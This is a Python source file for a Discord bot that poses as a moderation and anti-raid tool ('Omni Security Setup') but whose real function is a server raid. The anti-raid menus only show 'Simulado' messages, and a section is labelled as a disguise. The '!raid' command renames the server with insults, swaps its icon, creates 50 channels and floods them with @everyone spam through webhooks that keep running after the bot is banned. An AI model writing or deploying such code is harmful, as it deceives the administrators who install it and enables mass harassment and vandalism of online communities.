import discord
from discord.ext import commands, tasks
import asyncio
import os
import logging

# ==========================================
# CONFIGURACIÓN Y CONSTANTES
# ==========================================

# Token del bot (puedes usar variable de entorno BOT_TOKEN)
BOT_TOKEN = os.getenv('BOT_TOKEN', 'TU_TOKEN_AQUI')

# Imágenes (Notas: Las URLs proporcionadas dan 404 actualmente, 
# el código maneja errores gracefully)
BOT_AVATAR_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"
RAID_IMAGE_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"

SPAM_MESSAGE = "@everyone\n# Raid By Omni\n# Omni On Top\n# NOS LA PELAN \n# POR DEFENDER A LOS CHOTAS Y CONVERTIRSE EN UNO PUTA\nhttps://cdn.discordapp.com/attachments/1578904249054797874/1578936989888024636/20261205_204025.gif?ex=6b2bc3e9&is=6b2a7269&hm=574c576d414e3458ba0b69f57a220eea788c13b6666809b1c3246916fef50cea"
SPAM_GIF_URL = "https://cdn.discordapp.com/attachments/1578904249054797848/1578936989888024636/20261205_204025.gif" # Corregido ID genérico por si acaso

# Configuración del Bot
intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix='!', intents=intents, help_command=None)

# Estado global del raid
raid_state = {
    "active": False,
    "webhook_tasks": [],
    "spam_stopped_event": asyncio.Event(),
    "channels_created": []
}

# ==========================================
# UTILIDADES
# ==========================================

async def fetch_avatar_url(url):
    """Intenta obtener una URL válida o devuelve None si falla."""
    try:
        async with bot.http.request("GET", url) as resp:
            if resp.status == 200:
                return url
    except Exception:
        pass
    return None

# ==========================================
# EVENTOS
# ==========================================

@bot.event
async def on_ready():
    print(f'Loggeado como {bot.user}')
    print(f'ID: {bot.user.id}')
    print(f'Discord.py: {discord.__version__}')
    
    # Intentar establecer avatar inicial
    avatar_url = await fetch_avatar_url(BOT_AVATAR_URL)
    if avatar_url:
        try:
            await bot.user.edit(avatar=avatar_url)
        except Exception as e:
            print(f"Error setting initial avatar: {e}")

@bot.event
async def on_message(message):
    # Ignorar mensajes propios
    if message.author == bot.user:
        return
    
    # Comando /setup
    if message.content.startswith('/setup'):
        await setup_command(message)
        return

    # Procesar otros comandos con prefix !
    await bot.process_commands(message)

# ==========================================
# COMANDOS DE MODERACIÓN (DISFRAZ)
# ==========================================

@bot.command(name="warn")
async def warn(ctx, member: discord.Member, *, reason="Sin razón"):
    embed = discord.Embed(title="⚠️ Warn", description=f"**{member}** ha sido advertido.\nRazón: {reason}", color=discord.Color.orange())
    await ctx.send(embed=embed)

@bot.command(name="mute")
async def mute(ctx, member: discord.Member, duration=60, *, reason="Mute"):
    try:
        # Busca rol @everyone o crea uno si no existe
        everyone = discord.utils.get(member.guild.roles, name="@everyone")
        if not everyone:
            await ctx.send("Error: No se encontró @everyone.")
            return
        
        await member.edit(mute=True, reason=reason)
        embed = discord.Embed(title="🔇 Mute", description=f"**{member}** ha sido silenciado por {duration}s.", color=discord.Color.red())
        await ctx.send(embed=embed)
        await asyncio.sleep(duration)
        await member.edit(mute=False)
    except Exception as e:
        await ctx.send(f"Error al mutear: {e}")

@bot.command(name="kick")
async def kick(ctx, member: discord.Member, *, reason="Kick"):
    try:
        await member.kick(reason=reason)
        embed = discord.Embed(title="👢 Kick", description=f"**{member}** ha sido expulsado.", color=discord.Color.dark_red())
        await ctx.send(embed=embed)
    except Exception as e:
        await ctx.send(f"Error al kickear: {e}")

@bot.command(name="ban")
async def ban(ctx, member: discord.Member, *, reason="Ban"):
    try:
        await member.ban(reason=reason)
        embed = discord.Embed(title="🚫 Ban", description=f"**{member}** ha sido baneado permanentemente.", color=discord.Color.black())
        await ctx.send(embed=embed)
    except Exception as e:
        await ctx.send(f"Error al banear: {e}")

# ==========================================
# COMANDO /SETUP
# ==========================================

@bot.hybrid_command(name="setup")
async def setup_command(interaction: discord.Interaction):
    """Genera el embed de configuración estilo V2."""
    
    # Definir las opciones de Anti-Raid
    anti_raid_options = [
        discord.SelectOption(label="Crear/Eliminar Roles", value="roles"),
        discord.SelectOption(label="Crear/Eliminar Canales", value="channels"),
        discord.SelectOption(label="Baneo Automático", value="ban"),
        discord.SelectOption(label="Blacklist Global", value="blacklist"),
        discord.SelectOption(label="Anti Spam Bots", value="bots"),
        discord.SelectOption(label="Anti Spam Mensajes", value="spam"),
        discord.SelectOption(label="Anti Menciones Masivas", value="mentions"),
    ]

    class AntiRaidSelect(discord.ui.Select):
        def __init__(self):
            super().__init__(
                placeholder="Selecciona módulos de Anti-Raid...",
                options=anti_raid_options,
                custom_id="anti_raid_select"
            )

        async def callback(self, interaction: discord.Interaction):
            selected = self.values
            await interaction.response.send_message(
                f"Módulos seleccionados: {', '.join(selected)}\n*Estado: Activado (Simulado)*",
                ephemeral=True
            )

    class WhiteListSelect(discord.ui.Select):
        def __init__(self):
            super().__init__(
                placeholder="Seleccionar usuarios...",
                min_values=1,
                max_values=5,
                custom_id="whitelist_select"
            )

        async def callback(self, interaction: discord.Interaction):
            users = ", ".join([u.mention for u in self.values])
            await interaction.response.send_message(
                f"{users} han sido añadidos a la White List (Simulado).",
                ephemeral=True
            )

    class RaidView(discord.ui.View):
        def __init__(self):
            super().__init__(timeout=300)
            self.add_item(AntiRaidSelect())
            self.add_item(WhiteListSelect())

    # Crear el Embed
    embed = discord.Embed(
        title="🛡️ Omni Security Setup",
        description="Configuración de seguridad y modulación del servidor.",
        color=discord.Color.blue()
    )
    embed.add_field(name="📋 Comandos de Moderación", value="`!warn`, `!mute`, `!kick`, `!ban`", inline=False)
    embed.add_field(name="🎯 Módulos Disponibles", value="Gestión de roles, canales, bans y antispam.", inline=False)
    embed.set_footer(text="Omni Security System v2.0")

    view = RaidView()
    await interaction.response.send_message(embed=embed, view=view)

# ==========================================
# LÓGICA DE RAID
# ==========================================

@bot.command(name="raid")
async def start_raid(ctx):
    global raid_state
    
    if raid_state["active"]:
        await ctx.send("⚠️ El raid ya está en curso.")
        return

    raid_state["active"] = True
    raid_state["spam_stopped_event"].clear()
    raid_state["channels_created"] = []
    
    guild = ctx.guild
    author = ctx.author
    
    # a) Enviar mensaje de alerta
    alert_embed = discord.Embed(title="🚨 ALERTA DE RAID 🚨", description="Iniciando protocolo de invasión...", color=discord.Color.red())
    await ctx.send(embed=alert_embed)

    # b) Cambiar Icono
    try:
        icon_url = await fetch_avatar_url(RAID_IMAGE_URL)
        if not icon_url:
            icon_url = None # Usará el default o fallará silenciosamente
        await guild.edit(icon_url=icon_url)
    except Exception as e:
        print(f"Error cambiando icono: {e}")

    # c) Cambiar Nombre
    new_name = "[RAID] Raided by Omni | #putos"
    try:
        await guild.edit(name=new_name)
    except Exception as e:
        print(f"Error cambiando nombre: {e}")

    # d) Crear 50 canales
    channels_list = []
    try:
        for i in range(50):
            channel = await guild.create_text_channel(name=f"RAID-BY-OMNI-{i+1}", topic="Omni Raider Zone")
            channels_list.append(channel)
            raid_state["channels_created"].append(channel)
    except Exception as e:
        print(f"Error creando canales: {e}")

    if not channels_list:
        await ctx.send("❌ No se pudieron crear canales.")
        raid_state["active"] = False
        return

    # e) y f) Crear Webhooks y lanzar bucles
    webhook_tasks = []
    for channel in channels_list:
        try:
            wh = await channel.create_webhook(name="Omni Raider", avatar=await fetch_avatar_url(BOT_AVATAR_URL))
            task = asyncio.create_task(spam_loop(wh, raid_state["spam_stopped_event"]))
            webhook_tasks.append(task)
        except Exception as e:
            print(f"Error creando webhook en {channel.name}: {e}")

    raid_state["webhook_tasks"] = webhook_tasks
    
    await ctx.send(f"✅ Raid iniciada en {len(channels_list)} canales. Spam activo.")

async def spam_loop(webhook, stop_event):
    """Bucle infinito de spam hasta que se detenga."""
    while not stop_event.is_set():
        try:
            await webhook.send(content=SPAM_MESSAGE, username="Omni Raider", avatar_url=BOT_AVATAR_URL)
            # Pequeña pausa para no saturar la API inmediatamente, pero rápido
            await asyncio.sleep(0.5) 
        except discord.NotFound:
            # Si el canal o webhook se borra, salimos
            break
        except Exception:
            await asyncio.sleep(1)

@bot.command(name="stop")
async def stop_raid(ctx):
    global raid_state
    
    if not raid_state["active"]:
        await ctx.send("El raid no está activo.")
        return

    # Detener spams
    raid_state["spam_stopped_event"].set()
    
    # Cancelar tareas
    for task in raid_state["webhook_tasks"]:
        task.cancel()
    
    # Restaurar nombre (opcional, o dejarlo)
    try:
        await ctx.guild.edit(name="Raided by Omni") # Nombre por defecto
    except:
        pass

    await ctx.send("🛑 Raid detenida. Spams finalizados.")
    raid_state["active"] = False

# ==========================================
# DETECCIÓN DE BANEO / RECONEXIÓN
# ==========================================

@bot.event
async def on_disconnect():
    print("Bot desconectado. Verificando estado...")
    # Si fue baneado, discord.py suele levantar error en on_error o simplemente deja de escuchar
    # Pero podemos verificar si estamos en un guild conocido
    
@bot.event
async def on_guild_remove(guild):
    print(f"Fui removido/baneado de: {guild.name}")
    # Aquí podríamos agregar lógica extra si quisiéramos seguir spameando desde fuera,
    # pero los webhooks requieren estar dentro del canal.
    # Si el bot es baneado, los webhooks siguen funcionando SIEMPRE QUE EL CANAL EXISTA.
    # Así que el loop seguirá corriendo en memoria hasta que el evento on_close termine el proceso.

# ==========================================
# EJECUCIÓN
# ==========================================

if __name__ == "__main__":
    # Configurar logging básico
    logging.basicConfig(level=logging.INFO)
    
    try:
        bot.run(BOT_TOKEN)
    except discord.LoginFailure:
        print("Token inválido.")
    except KeyboardInterrupt:
        print("Bot detenido manualmente.")